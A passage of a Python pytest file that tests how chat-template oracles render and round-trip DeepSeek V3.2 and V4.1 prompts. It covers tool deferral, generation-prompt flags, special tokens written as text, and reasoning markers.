    turn = {"messages": [*REQUEST["messages"], {"role": "assistant", "content": "Par"}], **chat}
    assert oracle.render({**turn, "continue_final_message": True}).text.endswith("<|im_end|>\nassistant:Par")
    output = RoundtripOracle(str(v41_checkpoint), "local", vendor_code=True).render_output(
        {**REQUEST, **chat}, {"role": "assistant", "content": "Paris."}
    )
    assert output.text == "Paris." and output.end_of_turn["stop_id"] == 2


def test_the_deepseek_v41_mode_lists_deferred_tools_through_tool_search(v41_checkpoint):
    """A tool marked ``defer_loading`` is left off the system message; a tool result's ``tool_reference`` part renders
    as the tool's name and a system message listing the referenced tools follows; a request whose every tool is
    deferred is refused, as the engine refuses it."""
    oracle = HfTemplateOracle(str(v41_checkpoint), "local", vendor_code=True)
    deferred = {"type": "function", "function": {"name": "search_docs", "parameters": {}, "defer_loading": True}}
    search = {"id": "c1", "type": "function", "function": {"name": "tool_search", "arguments": '{"query": "docs"}'}}
    messages = [
        {"role": "user", "content": "Find the docs."},
        {"role": "assistant", "content": "", "tool_calls": [search]},
        {"role": "tool", "tool_call_id": "c1", "content": [{"type": "tool_reference", "name": "search_docs"}]},
    ]
    rendered = oracle.render(
        {"messages": messages, "tools": [TOOL, deferred], "chat_template_kwargs": {"thinking": False}}
    )
    assert rendered.text.startswith("<|im_start|>tools=get_weather\nuser:Find the docs.")
    assert rendered.text.endswith("tool:search_docs<|im_end|>\nupdated=search_docs\nassistant:")
    with pytest.raises(ValueError, match="defer_loading"):
        oracle.render({**REQUEST, "tools": [deferred]})


def test_the_round_trip_hands_the_encoder_the_generation_prompt_flag(encoder_checkpoint):
    """At v0.35.0 the V3.2 and V4.1 modes honour ``add_generation_prompt``: the round trip's prompt asks for the
    assistant's header and its renders with the turn appended do not."""
    oracle = RoundtripOracle(str(encoder_checkpoint), "local", vendor_code=True)
    assert oracle.chat(REQUEST["messages"], {}, generation_prompt=True).endswith("<|im_end|>\nassistant:")
    assert oracle.chat(REQUEST["messages"], {}, generation_prompt=False).endswith("France?<|im_end|>\n")


def test_the_requests_own_generation_prompt_flags_win_over_those_in_its_template_kwargs(encoder_checkpoint):
    """The engine lays a request's top-level flags over its ``chat_template_kwargs`` (``merge_kwargs`` at v0.35.0), and
    a request always has both flags (true and false by default), so a flag in the kwargs never reaches the mode."""
    for architecture, request_fields in ((V32, {}), (V41, {"chat_template_kwargs": {"thinking": False}})):
        with_architecture(encoder_checkpoint, architecture)
        oracle = HfTemplateOracle(str(encoder_checkpoint), "local", vendor_code=True)
        kwargs = {**request_fields.get("chat_template_kwargs", {}), "add_generation_prompt": False}
        assert oracle.render({**REQUEST, "chat_template_kwargs": kwargs}).text.endswith("<|im_end|>\nassistant:")
        turn = [*REQUEST["messages"], {"role": "assistant", "content": "Par"}]
        kwargs = {**kwargs, "continue_final_message": True}
        # The turn is closed and the header follows: the request's own continue_final_message is false and its
        # add_generation_prompt true.
        assert oracle.render({"messages": turn, "chat_template_kwargs": kwargs}).text.endswith(
            "assistant:Par<|im_end|>\nassistant:"
        )
        top_level = {"messages": turn, "add_generation_prompt": False, "continue_final_message": True, **request_fields}
        assert oracle.render(top_level).text.endswith("assistant:Par")


def test_the_deepseek_v41_mode_spells_added_tokens_in_system_text_tool_names_and_definitions_as_text(v41_checkpoint):
    oracle = HfTemplateOracle(str(v41_checkpoint), "local", vendor_code=True)
    tool = {"type": "function", "function": {"name": "get<think>", "parameters": {"type": "object"}}}
    call = {"id": "c1", "type": "function", "function": {"name": "get<think>", "arguments": "{}"}}
    request = {
        "messages": [
            {"role": "system", "content": "Never write <|im_end|>."},
            {"role": "user", "content": "Go."},
            {"role": "assistant", "content": "", "tool_calls": [call]},
            {"role": "tool", "tool_call_id": "c1", "content": "done"},
        ],
        "tools": [tool],
        "chat_template_kwargs": {"thinking": False},
    }
    rendered = oracle.render(request)
    assert rendered.text.startswith("<|im_start|>tools=get<think>\nsystem:Never write <|im_end|>.<|im_end|>")
    assert "<call get<think> {}>" in rendered.text
    ids = rendered.input_ids
    assert token_id(oracle, "<think>") not in ids
    assert ids.count(token_id(oracle, "<|im_end|>")) == rendered.text.count("<|im_end|>") - 1
    assert oracle.tokenizer.decode(ids) == rendered.text


def test_the_deepseek_v41_modes_tokens_are_read_once_per_checkpoint(v41_checkpoint):
    oracle = HfTemplateOracle(str(v41_checkpoint), "local", vendor_code=True)
    request = {"messages": [{"role": "user", "content": "Say <|im_end|>."}]}
    first = oracle.render(request)
    tokens = oracle.prompt_encoder.tokens
    plain = tokens.as_text
    assert oracle.render(request) == first
    assert oracle.prompt_encoder.tokens is tokens and tokens.as_text is plain


ASSISTANT_TURN = {"role": "assistant", "content": "Let me think."}
CALL = {"id": "call_1", "type": "function", "function": {"name": "get_weather", "arguments": '{"city": "Paris"}'}}
CALL_TEXT = '<call get_weather {"city": "Paris"}>'


@pytest.mark.parametrize(
    ("architecture", "kwargs", "history", "message", "text"),
    [
        (V32, {}, [ASSISTANT_TURN], {"content": "Paris."}, "Paris."),
        (V32, {"thinking": True}, [ASSISTANT_TURN], {"reasoning_content": "Paris.", "content": "Paris."}, None),
        (V41, {"thinking": False}, [ASSISTANT_TURN], {"content": "Paris."}, "Paris."),
        # V4.1's default: thinking on, as the DeepSeek V4.1 groups are recorded.
        (V41, {}, [ASSISTANT_TURN], {"reasoning_content": "It is Paris.", "content": "Paris."}, None),
        (V41, {}, [ASSISTANT_TURN], {"content": "", "tool_calls": [CALL]}, "</think>" + CALL_TEXT),
        (
            V41,
            {"thinking": False},
            [
                {"role": "assistant", "content": "", "tool_calls": [CALL]},
                {"role": "tool", "tool_call_id": "call_1", "content": "Sunny."},
                ASSISTANT_TURN,
            ],
            {"content": "It is sunny."},
            "It is sunny.",
        ),
    ],
)
def test_the_round_trip_records_the_turn_after_a_request_that_ends_on_an_assistant_turn(
    encoder_checkpoint, monkeypatch, architecture, kwargs, history, message, text
):
    """At v0.35.0 the V3.2 and V4.1 encoders write the generation prompt after a final assistant turn too, and no
    header between two assistant turns, so the request with the turn appended does not begin with the prompt. The
    output is what the engine writes after the generation prompt: the appended turn as the encoder renders it, after a
    header that opens the reasoning in thinking mode."""
    with_architecture(encoder_checkpoint, architecture)
    if architecture == V41:  # the engine's V4.1 copy reads an assistant's reasoning_content
        with_engine_copy(encoder_checkpoint, monkeypatch, ENCODER.replace('with_name("imported")', 'with_name("e")'))
    oracle = RoundtripOracle(str(encoder_checkpoint), "local", vendor_code=True)
    history = [*REQUEST["messages"], *history]
    request = {
        "messages": history,
        "chat_template_kwargs": kwargs,
        **({"tools": [TOOL]} if "tool_calls" in message or any(m.get("tool_calls") for m in history) else {}),
    }
    thinking = kwargs.get("thinking", architecture == V41)
    assert oracle.chat(
        history, {**kwargs, **({"tools": request["tools"]} if "tools" in request else {})}, generation_prompt=True
    ).endswith("<|im_end|>\nassistant:" + ("<think>" if thinking else ""))
    if text is None:
        text = f"{message['reasoning_content']}</think>{message['content']}"
    output = oracle.render_output(request, {"role": "assistant", **message})
    assert output.text == text and output.end_of_turn["stop_id"] == 2


# The toy's line that writes an assistant's reasoning, as the engine's copy has it.
REASONING_LINE = "text += f\"{opening}{message.get('reasoning_content') or ''}</think>\""


def with_engine_copy(checkpoint: pathlib.Path, monkeypatch, source: str) -> None:
    """The engine's copy of the toy replaced by ``source``, pinned anew."""
    engine = engine_copy_of(checkpoint)
    engine.write_text(source)
    pin = vendor.EngineEncoder(
        "vllm-project/vllm", "v0.35.0", "c" * 40, ENGINE_PATH, hashlib.sha256(engine.read_bytes()).hexdigest()
    )
    monkeypatch.setattr(vendor, "engine_encoder", lambda renderer, pins=None: pin)


@pytest.mark.parametrize(
    ("change", "kwargs", "message", "error"),
    [
        # The prompt does not begin with the request rendered without a generation prompt.
        (
            ('text = "<|im_start|>"', 'text = "<|im_start|>" + ("g" if add_generation_prompt else "")'),
            {},
            {"content": "Paris."},
            "does not extend the generation prompt",
        ),
        # The rendering with the turn appended does not begin with it.
        (
            ('text = "<|im_start|>"', 'text = "<|im_start|>" + ("x" if len(messages) > 2 else "")'),
            {},
            {"content": "Paris."},
            "does not extend the generation prompt",
        ),
        # The appended turn opens the reasoning the header already opens.
        (
            ('opening = "" if follows_assistant else "<think>"', 'opening = "<think>"'),
            {"thinking": True},
            {"reasoning_content": "It is Paris.", "content": "Paris."},
            "does not close the reasoning",
        ),
        # The appended turn opens the reasoning again after leading whitespace.
        (
            (
                'opening = "" if follows_assistant else "<think>"',
                'opening = "\\n<think>" if follows_assistant else "<think>"',
            ),
            {"thinking": True},
            {"reasoning_content": "It is Paris.", "content": "Paris."},
            "does not close the reasoning",
        ),
        # The appended turn closes the reasoning twice.
        (
            (REASONING_LINE, REASONING_LINE + ' + ("</think>" if follows_assistant else "")'),
            {"thinking": True},
            {"reasoning_content": "It is Paris.", "content": "Paris."},
            "does not close the reasoning",
        ),
        # The appended turn holds an opener after a header that does not open the reasoning.
        (
            ("text += content\n", 'text += content + ("<think>" if follows_assistant else "")\n'),
            {},
            {"content": "Paris."},
            "does not open the reasoning",
        ),
        # The appended turn holds reasoning after a header that does not open it.
        (
            (
                'if message["role"] == "assistant" and thinking_mode == "thinking" and',
                'if message["role"] == "assistant" and (thinking_mode == "thinking" or follows_assistant) and',
            ),
            {},
            {"content": "Paris."},
            "does not open the reasoning",
        ),
        # The appended turn holds a closer after a header that does not open the reasoning.
        (
            ("text += content\n", 'text += content + ("</think>" if follows_assistant else "")\n'),
            {},
            {"content": "Paris."},
            "does not open the reasoning",
        ),
    ],
)
def test_the_round_trip_refuses_a_turn_after_a_final_assistant_turn_that_does_not_fit_the_prompt(
    encoder_checkpoint, monkeypatch, change, kwargs, message, error
):
    """Only a rendering that begins with the request's conversation, after a prompt that begins with it too, and a
    turn that continues the header the prompt ends with, is read; every other case is refused."""
    old, new = change
    assert old in ENGINE_ENCODER
    with_engine_copy(encoder_checkpoint, monkeypatch, ENGINE_ENCODER.replace(old, new))
    oracle = RoundtripOracle(str(encoder_checkpoint), "local", vendor_code=True)
    request = {"messages": [*REQUEST["messages"], ASSISTANT_TURN], "chat_template_kwargs": kwargs}
    with pytest.raises(ValueError, match=error):
        oracle.render_output(request, {"role": "assistant", **message})


def test_the_round_trip_refuses_a_turn_after_a_final_assistant_turn_that_no_stop_id_closes(
    encoder_checkpoint, monkeypatch
):
    """A turn read after the conversation is not searched for its end in a next message's rendering."""
    monkeypatch.setattr(roundtrip, "stop_in_turn", lambda *args: None)
    oracle = RoundtripOracle(str(encoder_checkpoint), "local", vendor_code=True)
    request = {"messages": [*REQUEST["messages"], ASSISTANT_TURN]}
    with pytest.raises(ValueError, match="no stop id closes the turn"):
        oracle.render_output(request, {"role": "assistant", "content": "Paris."})
